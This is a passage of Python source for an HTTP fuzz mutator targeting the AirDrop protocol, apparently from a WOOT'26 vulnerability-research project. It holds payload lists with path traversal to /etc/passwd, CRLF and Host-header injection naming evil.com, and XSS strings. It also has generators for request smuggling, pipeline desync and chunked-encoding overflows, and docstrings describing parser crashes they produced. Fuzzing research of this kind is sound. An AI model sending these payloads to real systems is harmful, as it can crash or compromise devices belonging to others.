# ============================================================================
# Paper:   Protocol Prying: Systematic Vulnerability Research in the Apple
#          AirDrop and Android Quick Share Proximity Transfer Protocols
# Venue:   WOOT'26 (20th USENIX WOOT Conference on Offensive Technologies)
# Authors: Arash Ale Ebrahim, Nils Ole Tippenhauer
# ============================================================================
"""
HTTP-layer mutator for AirDrop protocol.

V21: Major overhaul targeting Network.framework HTTP/1 parser.

Crash analysis from V20 showed 2 of 3 crash classes are in Apple's
Network.framework:
  - C2: SIGSEGV at NULL+0x300 in nw_protocol_http1_connect()
  - C3: SIGTRAP in nw_http_fields_get_count() (llhttp parser)

Both crash in the HTTP protocol layer, not in the plist/request body.
This means HTTP framing mutations are NOT just DoS — they hit real
parsing bugs in the Network framework shared by all Apple processes.

New strategies focus on:
  - HTTP state machine confusion (partial requests, interleaved framing)
  - Header field parsing edge cases (obs-fold, null bytes, empty names)
  - Chunked encoding state corruption (mid-chunk close, overflow sizes)
  - Connection-level attacks (pipelining with mismatched Content-Length)
  - HTTP/1.1 → HTTP/2 upgrade confusion
  - Response desync via keep-alive + bad framing
"""

from __future__ import annotations

import copy
import random
import struct
from typing import Optional

from ..core.corpus import AirDropInput


INTERESTING_METHODS = [
    "POST", "GET", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD",
    "TRACE", "CONNECT", "PROPFIND", "MKCOL",
    "A" * 100,     # Long method
    "A" * 10000,   # Very long method
    "",             # Empty method
    "\x00POST",    # Null prefix
    "POST\r\nX: Y",  # CRLF injection in method
    "POST\x00",      # V21: null-terminated method
    " POST",          # V21: leading space
    "POST\t",         # V21: tab suffix
    "P" * 65536,      # V21: method longer than typical buffer
]

INTERESTING_PATHS = [
    "/Discover", "/Ask", "/Upload",  # Valid
    "/discover", "/ask", "/upload",  # Case variation
    "/", "/index.html", "/admin",
    "/../../../etc/passwd",
    "/Discover/../../../etc/passwd",
    "/Discover\x00/hidden",
    "/%2e%2e/%2e%2e/etc/passwd",
    "/Discover?" + "A" * 10000,
    "/Discover#fragment",
    "/" + "A" * 65536,
    "/\r\nHost: evil.com\r\n",
    "/Discover HTTP/1.1\r\nHost: x\r\n\r\nGET /second",  # Smuggling
    "//Discover",
    "/./Discover",
    "/Discover/extra/path",
    "/*",
    "/Discover;param=value",
    # V21: Paths targeting Network.framework URL parser
    "/Discover%00",           # null in percent-encoded path
    "/Discover\t",            # tab in path
    "/Discover\x0b",          # vertical tab
    "/Discover\x0c",          # form feed
    "/%2F%2FDiscover",        # double-encoded slash
    "/Discover\r",            # bare CR
    "/Discover\n",            # bare LF
    "/Discover\r\n",          # embedded CRLF
    "/" + "\x00" * 256,       # null-filled path
    "/Discover?" + "&" * 1000,  # query string edge
]

# V19: Valid-only paths — used 80% of the time to keep exploring
# deep body-parser surfaces instead of triggering V1 SIGTRAP
VALID_PATH_VARIANTS = [
    "/Discover", "/Ask", "/Upload",
    "/Discover", "/Ask", "/Upload",   # weighted duplicates
    "/Discover", "/Ask",
    # Case variations — tests router normalization
    "/discover", "/ask", "/upload",
    "/DISCOVER", "/ASK", "/UPLOAD",
    # Suffix variants — might bypass route check but still reach parser
    "/Discover/", "/Ask/", "/Upload/",
    "//Discover", "//Ask", "//Upload",
    "/./Discover", "/./Ask", "/./Upload",
    "/Discover;param", "/Ask;param", "/Upload;param",
]

INTERESTING_HEADERS = {
    # Content manipulation
    "Content-Length": [
        "0", "-1", "99999999", "18446744073709551615",
        "0x1000", "1e10", "NaN", "",
    ],
    "Transfer-Encoding": [
        "chunked", "gzip", "deflate", "identity",
        "chunked, chunked",  # Double chunked
        "chunked\x00",       # Null terminator
        # V21: TE values targeting llhttp parser in Network.framework
        " chunked",           # Leading space
        "chunked ",           # Trailing space
        "\tchunked",          # Tab prefix
        "Chunked",            # Mixed case
        "CHUNKED",            # All caps
        "chunked;ext",        # Extension
        "chunked\r\n chunked",  # obs-fold continuation
    ],
    "Content-Type": [
        "application/octet-stream",
        "text/html",
        "application/x-plist",
        "application/x-dvzip",
        "../../../etc/passwd",
        "A" * 10000,
        # V21: Content-Type edge cases
        "",                     # empty
        "\x00",                 # null byte
        "application/octet-stream\x00text/html",  # null-split
        "multipart/form-data; boundary=" + "A" * 1000,
    ],
    "Connection": [
        "close", "keep-alive", "upgrade",
        "close\r\nX-Injected: true",
        # V21: Connection header edge cases
        "keep-alive, upgrade",
        "close, keep-alive",      # conflicting
        "",                        # empty
        "Upgrade",                 # case variation
        "h2c",                     # HTTP/2 cleartext upgrade
    ],
    "Host": [
        "localhost", "127.0.0.1", "::1",
        "evil.com", "" , "A" * 10000,
        # V21: Host parsing edge cases
        "localhost:8770",
        "[::1]:8770",
        "localhost\x00evil.com",   # null-split host
        "\r\n",                     # bare CRLF
    ],
    "User-Agent": [
        "AirDrop/1.0",
        "",
        "A" * 10000,
        "<script>alert(1)</script>",
    ],
    "X-Apple-Request-UUID": [
        "00000000-0000-0000-0000-000000000000",
        "../../../etc/passwd",
        "A" * 1000,
    ],
    "TotalBytes": [
        "0", "-1", "1", "999999999999",
        "9223372036854775807",   # INT64_MAX
        "9223372036854775808",   # INT64_MAX+1 (causes hang)
        "18446744073709551615",  # UINT64_MAX
        "AAAA",                  # Non-numeric
        "",                      # Empty
    ],
    "TransferID": [
        "", "00000000-0000-0000-0000-000000000000",
        "../../../etc/passwd", "A" * 1000,
    ],
    # V21: Headers specifically targeting Network.framework HTTP/1 parser
    "Expect": [
        "100-continue",
        "",
        "200-ok",
    ],
    "Upgrade": [
        "h2c",
        "websocket",
        "TLS/1.0",
        "SHTTP/1.3",
    ],
}


class HTTPMutator:
    """Protocol-aware HTTP-layer mutator.

    V21: Expanded from 13 to 24 strategies, specifically targeting
    Network.framework's nw_protocol_http1 and llhttp parser.
    """

    # V21: Strategy list with weights — Network.framework-targeting strategies
    # get higher weight since they produced C2/C3 crashes in V20.
    STRATEGIES = [
        # Original strategies
        ("method_fuzz", 4),
        ("path_fuzz", 4),
        ("header_inject", 6),
        ("header_remove", 3),
        ("header_duplicate", 4),
        ("content_length_smuggle", 6),
        ("chunked_abuse", 8),       # V21: boosted — C3 from chunked edge cases
        ("request_smuggling", 6),
        ("pipeline", 6),            # V21: boosted — pipelining confusion
        ("http_version_fuzz", 4),
        ("raw_malformed", 3),
        ("header_overflow", 3),
        ("crlf_injection", 4),
        # V21: New strategies targeting Network.framework HTTP/1 parser
        ("header_field_torture", 8),   # obs-fold, null bytes, empty names, long values
        ("partial_request", 7),        # Incomplete HTTP — confuses parser state machine
        ("chunked_state_corrupt", 8),  # Chunked encoding state machine attacks
        ("pipeline_desync", 7),        # Pipeline with mismatched framing
        ("http_upgrade_confusion", 5), # HTTP/2 upgrade on HTTP/1 body
        ("header_continuation", 6),    # RFC 7230 obs-fold (deprecated but parsed)
        ("body_framing_conflict", 8),  # Multiple conflicting body signals
        ("response_desync_probe", 5),  # Trigger server to miscount body bytes
        ("connection_state_attack", 6), # Keep-alive + bad framing combos
        ("llhttp_edge_cases", 8),      # Specific patterns that confuse llhttp
        ("multi_message_attack", 6),   # Multiple full HTTP messages in one write
    ]

    def mutate(self, inp: AirDropInput, num_mutations: int = 1) -> AirDropInput:
        """Apply HTTP-level mutations."""
        result = copy.deepcopy(inp)
        result.origin = "mutated"
        result.parent_id = inp.fingerprint()

        strategies = [s[0] for s in self.STRATEGIES]
        weights = [s[1] for s in self.STRATEGIES]

        for _ in range(num_mutations):
            strategy = random.choices(strategies, weights=weights, k=1)[0]
            result.mutation_log.append(f"http:{strategy}")

            if strategy == "method_fuzz":
                result.http_method = random.choice(INTERESTING_METHODS)

            elif strategy == "path_fuzz":
                # V19: 80% valid paths (deep body parser), 20% invalid (route testing)
                if random.random() < 0.80:
                    result.endpoint = random.choice(VALID_PATH_VARIANTS).lstrip("/")
                else:
                    result.endpoint = random.choice(INTERESTING_PATHS).lstrip("/")

            elif strategy == "header_inject":
                header_name = random.choice(list(INTERESTING_HEADERS.keys()))
                header_value = random.choice(INTERESTING_HEADERS[header_name])
                result.http_headers[header_name] = header_value

            elif strategy == "header_remove":
                # Remove a standard header to test missing-header handling
                standard_headers = [
                    "Content-Type", "Content-Length", "User-Agent",
                    "Connection", "Host", "Transfer-Encoding",
                ]
                header_to_remove = random.choice(standard_headers)
                # Signal the encoder to suppress this header via a sentinel
                result.http_headers[f"X-AirFuzz-Remove-{header_to_remove}"] = "1"
                # Also remove if already set by a prior mutation
                result.http_headers.pop(header_to_remove, None)

            elif strategy == "header_duplicate":
                # Add duplicate headers
                header_name = random.choice(list(INTERESTING_HEADERS.keys()))
                result.http_headers[header_name] = random.choice(
                    INTERESTING_HEADERS[header_name]
                )
                result.http_headers[header_name + " "] = random.choice(
                    INTERESTING_HEADERS[header_name]
                )

            elif strategy == "content_length_smuggle":
                result.raw_bytes = self._content_length_smuggle(result)

            elif strategy == "chunked_abuse":
                result.raw_bytes = self._chunked_abuse(result)

            elif strategy == "request_smuggling":
                result.raw_bytes = self._request_smuggling(result)

            elif strategy == "pipeline":
                result.raw_bytes = self._pipeline_abuse(result)

            elif strategy == "http_version_fuzz":
                result.raw_bytes = self._http_version_fuzz(result)

            elif strategy == "raw_malformed":
                result.raw_bytes = self._raw_malformed()

            elif strategy == "header_overflow":
                result.http_headers["X-Overflow"] = "A" * random.choice([
                    1000, 10000, 65536, 1048576,
                ])

            elif strategy == "crlf_injection":
                result.http_headers["X-CRLF"] = (
                    "value\r\nInjected-Header: pwned\r\n"
                )

            # V21: New strategies
            elif strategy == "header_field_torture":
                result.raw_bytes = self._header_field_torture(result)

            elif strategy == "partial_request":
                result.raw_bytes = self._partial_request(result)

            elif strategy == "chunked_state_corrupt":
                result.raw_bytes = self._chunked_state_corrupt(result)

            elif strategy == "pipeline_desync":
                result.raw_bytes = self._pipeline_desync(result)

            elif strategy == "http_upgrade_confusion":
                result.raw_bytes = self._http_upgrade_confusion(result)

            elif strategy == "header_continuation":
                result.raw_bytes = self._header_continuation(result)

            elif strategy == "body_framing_conflict":
                result.raw_bytes = self._body_framing_conflict(result)

            elif strategy == "response_desync_probe":
                result.raw_bytes = self._response_desync_probe(result)

            elif strategy == "connection_state_attack":
                result.raw_bytes = self._connection_state_attack(result)

            elif strategy == "llhttp_edge_cases":
                result.raw_bytes = self._llhttp_edge_cases(result)

            elif strategy == "multi_message_attack":
                result.raw_bytes = self._multi_message_attack(result)

        return result

    # ── Original strategies ───────────────────────────────────

    def _content_length_smuggle(self, inp: AirDropInput) -> bytes:
        """CL.TE or TE.CL smuggling attempt."""
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        # CL.TE: Content-Length + Transfer-Encoding
        smuggle = random.choice(["cl_te", "te_cl", "double_cl"])

        if smuggle == "cl_te":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"User-Agent: AirDrop/1.0\r\n"
            req += b"\r\n"
            req += body
        elif smuggle == "te_cl":
            chunk = f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"Content-Length: 999999\r\n"
            req += b"User-Agent: AirDrop/1.0\r\n"
            req += b"\r\n"
            req += chunk
        else:  # double_cl
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Content-Length: 0\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"User-Agent: AirDrop/1.0\r\n"
            req += b"\r\n"
            req += body
        return req

    def _chunked_abuse(self, inp: AirDropInput) -> bytes:
        """Malformed chunked encoding."""
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        abuse = random.choice([
            "negative_chunk", "huge_chunk", "no_terminator",
            "extension", "trailers",
            # V21: new chunked edge cases
            "zero_then_data", "chunk_overflow_32", "chunk_overflow_64",
            "empty_chunks", "chunk_split_crlf",
        ])

        req = f"POST {path} HTTP/1.1\r\n".encode()
        req += b"Transfer-Encoding: chunked\r\n"
        req += b"User-Agent: AirDrop/1.0\r\n"
        req += b"Connection: close\r\n"
        req += b"\r\n"

        if abuse == "negative_chunk":
            req += b"-1\r\n" + body + b"\r\n0\r\n\r\n"
        elif abuse == "huge_chunk":
            req += b"FFFFFFF\r\n" + body + b"\r\n0\r\n\r\n"
        elif abuse == "no_terminator":
            req += f"{len(body):x}\r\n".encode() + body + b"\r\n"
            # Missing 0\r\n\r\n
        elif abuse == "extension":
            req += f"{len(body):x};ext=value\r\n".encode() + body + b"\r\n0\r\n\r\n"
        elif abuse == "trailers":
            req += f"{len(body):x}\r\n".encode() + body + b"\r\n"
            req += b"0\r\n"
            req += b"X-Trailer: evil\r\n"
            req += b"\r\n"
        elif abuse == "zero_then_data":
            # Send 0-length terminator, then more data
            req += b"0\r\n\r\n"
            req += body
        elif abuse == "chunk_overflow_32":
            # Chunk size that overflows 32-bit integer
            req += b"100000000\r\n" + body + b"\r\n0\r\n\r\n"
        elif abuse == "chunk_overflow_64":
            # Chunk size near UINT64_MAX
            req += b"FFFFFFFFFFFFFFFE\r\n" + body + b"\r\n0\r\n\r\n"
        elif abuse == "empty_chunks":
            # Multiple zero-length chunks before data
            for _ in range(random.randint(3, 20)):
                req += b"0\r\n\r\n"
            req += f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
        elif abuse == "chunk_split_crlf":
            # Split chunk size across CRLF boundary
            req += f"{len(body):x}".encode() + b"\r" + body + b"\n0\r\n\r\n"

        return req

    def _request_smuggling(self, inp: AirDropInput) -> bytes:
        """HTTP request smuggling / desync."""
        path = f"/{inp.endpoint}"
        # First request
        req = f"POST {path} HTTP/1.1\r\n".encode()
        req += b"Content-Length: 5\r\n"
        req += b"User-Agent: AirDrop/1.0\r\n"
        req += b"Connection: keep-alive\r\n"
        req += b"\r\n"
        req += b"AAAAA"
        # Smuggled second request
        req += f"POST /Upload HTTP/1.1\r\n".encode()
        req += b"Content-Length: 100\r\n"
        req += b"User-Agent: AirDrop/1.0\r\n"
        req += b"\r\n"
        req += b"SMUGGLED" * 13  # 104 bytes
        return req

    def _pipeline_abuse(self, inp: AirDropInput) -> bytes:
        """HTTP pipelining — multiple requests in one TCP write."""
        from ..protocol.encoder import encode_plist
        body = encode_plist({})
        req = bytearray()
        for _ in range(random.randint(2, 10)):
            endpoint = random.choice(["/Discover", "/Ask", "/Upload", "/NotExist"])
            req += f"POST {endpoint} HTTP/1.1\r\n".encode()
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"User-Agent: AirDrop/1.0\r\n"
            req += b"Connection: keep-alive\r\n"
            req += b"\r\n"
            req += body
        return bytes(req)

    def _http_version_fuzz(self, inp: AirDropInput) -> bytes:
        """Fuzz the HTTP version string."""
        path = f"/{inp.endpoint}"
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b""

        version = random.choice([
            "HTTP/0.9", "HTTP/1.0", "HTTP/1.1", "HTTP/2.0",
            "HTTP/9.9", "HTTP/", "HTTP/1.", "HTTZ/1.1",
            "", "GARBAGE", "HTTP/1.1\r\nX: injected",
            # V21: More version edge cases
            "HTTP/1.1 ",     # trailing space
            "HTTP/1.1\t",    # trailing tab
            "HTTP / 1.1",    # spaces in version
            "HTTP/01.01",    # leading zeros
            "HTTP/1.1\x00",  # null terminator
            "HTTP/3.0",      # HTTP/3
            "HTTP\r\n/1.1",  # CRLF in version
        ])

        req = f"POST {path} {version}\r\n".encode()
        req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        req += b"User-Agent: AirDrop/1.0\r\n"
        req += b"Connection: close\r\n"
        req += b"\r\n"
        req += body
        return req

    def _raw_malformed(self) -> bytes:
        """Completely malformed HTTP."""
        return random.choice([
            b"\x00" * 100,
            b"\xff" * 100,
            b"GET / HTTP/1.1\r\n\r\n",  # GET instead of POST
            b"\r\n\r\n",                  # Just terminators
            b"POST ",                     # Incomplete request line
            b"POST /Discover HTTP/1.1\r\n" * 100,  # Header flood
            b"A" * 65536,                 # Just 'A's
            b"\x16\x03\x01\x00\x05\x01\x00\x01\x02\x00",  # TLS-like
            # V21: New raw patterns targeting llhttp
            b"POST /Discover HTTP/1.1\r\n\r\n",  # No headers at all
            b"POST /Discover HTTP/1.1\n\n",        # LF-only line endings
            b"POST /Discover HTTP/1.1\r\r",        # CR-only line endings
            b"\r\n" * 100 + b"POST /Discover HTTP/1.1\r\n\r\n",  # Leading CRLFs
            b"POST /Discover HTTP/1.1\r\nHost: localhost\r\n" + b"\x00" * 50 + b"\r\n\r\n",  # nulls before body
        ])

    # ── V21: New strategies targeting Network.framework ───────

    def _header_field_torture(self, inp: AirDropInput) -> bytes:
        """Target HTTP header field parsing in Network.framework's llhttp.

        The C3 crash (nw_http_fields_get_count) shows the header field
        parser is vulnerable. These mutations aim to trigger similar bugs.
        """
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        torture = random.choice([
            "empty_header_name",      # ": value\r\n"
            "null_in_header_name",    # "Hea\x00der: value\r\n"
            "null_in_header_value",   # "Header: va\x00lue\r\n"
            "no_colon_header",        # "JustAValue\r\n"
            "space_before_colon",     # "Header : value\r\n"
            "multi_colon",            # "He:ad:er: value\r\n"
            "very_long_header_name",  # 64KB header name
            "very_long_header_value", # 64KB header value
            "many_headers",           # 1000+ headers
            "binary_header_values",   # Non-ASCII header values
            "empty_value",            # "Header:\r\n" (no value at all)
            "only_whitespace_value",  # "Header:   \r\n"
            "duplicate_content_type", # Multiple Content-Type headers
            "mixed_line_endings",     # Mix \r\n and \n
        ])

        req = f"POST {path} HTTP/1.1\r\n".encode()
        req += b"Host: localhost\r\n"

        if torture == "empty_header_name":
            req += b": empty-name-value\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "null_in_header_name":
            req += b"X-Hea\x00der: value\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "null_in_header_value":
            req += b"X-Custom: val\x00ue\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "no_colon_header":
            req += b"JustARandomLine\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "space_before_colon":
            req += b"Content-Length : " + str(len(body)).encode() + b"\r\n"
        elif torture == "multi_colon":
            req += b"X:Y:Z: complex:value\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "very_long_header_name":
            req += b"X-" + b"A" * random.choice([4096, 16384, 65536]) + b": 1\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "very_long_header_value":
            req += b"X-Long: " + b"B" * random.choice([4096, 16384, 65536]) + b"\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "many_headers":
            n_headers = random.choice([100, 500, 1000])
            for i in range(n_headers):
                req += f"X-H{i}: v{i}\r\n".encode()
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "binary_header_values":
            req += b"X-Binary: " + bytes(range(256)) + b"\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "empty_value":
            req += b"X-Empty:\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "only_whitespace_value":
            req += b"X-Spaces:   \t  \r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "duplicate_content_type":
            req += b"Content-Type: application/octet-stream\r\n"
            req += b"Content-Type: text/html\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        elif torture == "mixed_line_endings":
            req += b"X-Mixed: value\n"  # LF only
            req += b"X-Also: value2\r\n"  # CRLF
            req += b"Content-Length: " + str(len(body)).encode() + b"\n"  # LF

        req += b"Connection: close\r\n"
        req += b"\r\n"
        req += body
        return req

    def _partial_request(self, inp: AirDropInput) -> bytes:
        """Send incomplete HTTP requests to confuse parser state machine.

        C2 (nw_protocol_http1_connect) crashes during connection setup,
        suggesting state machine confusion from partial/malformed requests.
        """
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        partial = random.choice([
            "no_body",           # Headers complete but no body
            "truncated_headers", # Header section incomplete
            "no_crlf_end",       # Missing final \r\n\r\n
            "only_request_line", # Just "POST /Discover HTTP/1.1\r\n"
            "body_then_headers", # Body before headers (reversed)
            "double_body",       # Send body twice
            "cl_but_no_body",    # Content-Length set but no body sent
        ])

        if partial == "no_body":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            # No body — server expects len(body) bytes
        elif partial == "truncated_headers":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Leng"  # Truncated header name
        elif partial == "no_crlf_end":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            # Missing empty line — server waiting for header end
        elif partial == "only_request_line":
            req = f"POST {path} HTTP/1.1\r\n".encode()
        elif partial == "body_then_headers":
            req = body
            req += f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"\r\n"
        elif partial == "double_body":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            req += body
            req += body  # Extra body data beyond Content-Length
        elif partial == "cl_but_no_body":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Content-Length: 99999\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            # Only send 10 bytes instead of 99999
            req += b"0123456789"
        else:
            req = f"POST {path} HTTP/1.1\r\n\r\n".encode()

        return req

    def _chunked_state_corrupt(self, inp: AirDropInput) -> bytes:
        """Attack chunked encoding state machine in Network.framework.

        C3 crash (nw_http_fields_get_count called from nw_http1_on_message_complete)
        shows the HTTP parser can get into a bad state during message completion.
        Target the transition from "reading chunks" to "message complete".
        """
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        attack = random.choice([
            "no_final_crlf",           # Missing CRLF after final 0 chunk
            "data_after_zero_chunk",   # Extra data after 0\r\n\r\n
            "nested_chunked",          # Chunked inside chunked
            "interleaved_te",          # Switch TE mid-stream
            "chunk_size_with_sign",    # +5\r\n or -5\r\n
            "chunk_size_leading_zero", # 005\r\n
            "chunk_size_hex_upper",    # Upper/mixed case hex
            "chunk_trailers_overflow", # Many trailers after 0
            "chunk_with_extension_overflow",  # Long chunk extension
        ])

        req = f"POST {path} HTTP/1.1\r\n".encode()
        req += b"Host: localhost\r\n"
        req += b"Transfer-Encoding: chunked\r\n"
        req += b"Connection: close\r\n"
        req += b"\r\n"

        chunk_hdr = f"{len(body):x}\r\n".encode()

        if attack == "no_final_crlf":
            req += chunk_hdr + body + b"\r\n0\r\n"  # Missing final \r\n
        elif attack == "data_after_zero_chunk":
            req += chunk_hdr + body + b"\r\n0\r\n\r\n"
            req += b"EXTRA DATA AFTER MESSAGE COMPLETE"
        elif attack == "nested_chunked":
            # Inner chunked body
            inner = f"{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
            outer_hdr = f"{len(inner):x}\r\n".encode()
            req += outer_hdr + inner + b"\r\n0\r\n\r\n"
        elif attack == "interleaved_te":
            half = len(body) // 2
            req += f"{half:x}\r\n".encode() + body[:half] + b"\r\n"
            # Now inject identity encoding mid-stream
            req += b"Content-Length: " + str(len(body) - half).encode() + b"\r\n"
            req += body[half:]
        elif attack == "chunk_size_with_sign":
            req += f"+{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
        elif attack == "chunk_size_leading_zero":
            req += f"000{len(body):x}\r\n".encode() + body + b"\r\n0\r\n\r\n"
        elif attack == "chunk_size_hex_upper":
            req += f"{len(body):X}\r\n".encode() + body + b"\r\n0\r\n\r\n"
        elif attack == "chunk_trailers_overflow":
            req += chunk_hdr + body + b"\r\n0\r\n"
            for i in range(random.randint(50, 500)):
                req += f"X-Trailer-{i}: {'A' * 100}\r\n".encode()
            req += b"\r\n"
        elif attack == "chunk_with_extension_overflow":
            ext = ";ext=" + "A" * random.choice([1000, 10000, 65536])
            req += f"{len(body):x}{ext}\r\n".encode() + body + b"\r\n0\r\n\r\n"

        return req

    def _pipeline_desync(self, inp: AirDropInput) -> bytes:
        """HTTP pipelining with desynchronized framing.

        Send multiple requests where the Content-Length of earlier requests
        overlaps into later requests, causing the parser to misinterpret
        request boundaries.
        """
        from ..protocol.encoder import encode_plist
        body1 = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        body2 = encode_plist({"SenderComputerName": "Fuzzer"})
        path = f"/{inp.endpoint}"

        desync = random.choice([
            "cl_overlap",       # CL of req1 overlaps into req2
            "req2_in_body1",    # Second request embedded in first body
            "mixed_framing",    # First chunked, second CL (different lengths)
            "zero_cl_chain",    # Multiple 0-length bodies in pipeline
        ])

        if desync == "cl_overlap":
            # CL claims body is larger than actual — parser reads into next request
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Content-Length: " + str(len(body1) + 50).encode() + b"\r\n"
            req += b"Connection: keep-alive\r\n"
            req += b"\r\n"
            req += body1
            # This part gets eaten as body of first request
            req += f"POST /Ask HTTP/1.1\r\n".encode()
            req += b"Content-Length: " + str(len(body2)).encode() + b"\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            req += body2

        elif desync == "req2_in_body1":
            # Embed a complete HTTP request inside the body of the first
            inner = b"POST /Upload HTTP/1.1\r\nHost: localhost\r\nContent-Length: 5\r\n\r\nHELLO"
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Content-Length: " + str(len(inner)).encode() + b"\r\n"
            req += b"Connection: keep-alive\r\n"
            req += b"\r\n"
            req += inner

        elif desync == "mixed_framing":
            # First request chunked, second Content-Length
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Transfer-Encoding: chunked\r\n"
            req += b"Connection: keep-alive\r\n"
            req += b"\r\n"
            req += f"{len(body1):x}\r\n".encode() + body1 + b"\r\n0\r\n\r\n"
            # Second request with different endpoint
            req += b"POST /Ask HTTP/1.1\r\n"
            req += b"Content-Length: " + str(len(body2)).encode() + b"\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            req += body2

        elif desync == "zero_cl_chain":
            req = bytearray()
            for i in range(random.randint(5, 20)):
                ep = random.choice(["/Discover", "/Ask"])
                req += f"POST {ep} HTTP/1.1\r\n".encode()
                req += b"Content-Length: 0\r\n"
                req += b"Connection: keep-alive\r\n"
                req += b"\r\n"
            # Final request with actual body
            req += f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Content-Length: " + str(len(body1)).encode() + b"\r\n"
            req += b"Connection: close\r\n"
            req += b"\r\n"
            req += body1
            req = bytes(req)

        return req

    def _http_upgrade_confusion(self, inp: AirDropInput) -> bytes:
        """HTTP/1.1 → HTTP/2 upgrade confusion.

        Send Upgrade headers to trigger protocol negotiation code paths
        in Network.framework.
        """
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
        path = f"/{inp.endpoint}"

        upgrade = random.choice([
            "h2c_upgrade",       # Standard HTTP/2 cleartext upgrade
            "websocket_upgrade", # WebSocket upgrade
            "tls_upgrade",       # Upgrade to TLS
            "h2_preface",        # Send HTTP/2 connection preface
        ])

        if upgrade == "h2c_upgrade":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Connection: Upgrade, HTTP2-Settings\r\n"
            req += b"Upgrade: h2c\r\n"
            req += b"HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA\r\n"  # Base64 SETTINGS frame
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif upgrade == "websocket_upgrade":
            req = f"GET {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Connection: Upgrade\r\n"
            req += b"Upgrade: websocket\r\n"
            req += b"Sec-WebSocket-Version: 13\r\n"
            req += b"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
            req += b"\r\n"
        elif upgrade == "tls_upgrade":
            req = f"POST {path} HTTP/1.1\r\n".encode()
            req += b"Host: localhost\r\n"
            req += b"Connection: Upgrade\r\n"
            req += b"Upgrade: TLS/1.0\r\n"
            req += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            req += b"\r\n"
            req += body
        elif upgrade == "h2_preface":
            # HTTP/2 connection preface (PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n)
            req = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
            # Followed by a SETTINGS frame
            req += b"\x00\x00\x00\x04\x00\x00\x00\x00\x00"  # Empty SETTINGS

        return req

    def _header_continuation(self, inp: AirDropInput) -> bytes:
        """RFC 7230 obs-fold (obsolete header folding / continuation lines).

        Headers can be continued on the next line by starting with SP or HT.
        This is deprecated but Network.framework's llhttp may still parse it.
        Getting the field count wrong here could trigger C3-like crashes.
        """
        from ..protocol.encoder import encode_plist
        body = encode_plist(inp.plist_data) if inp.plist_data else b"test"
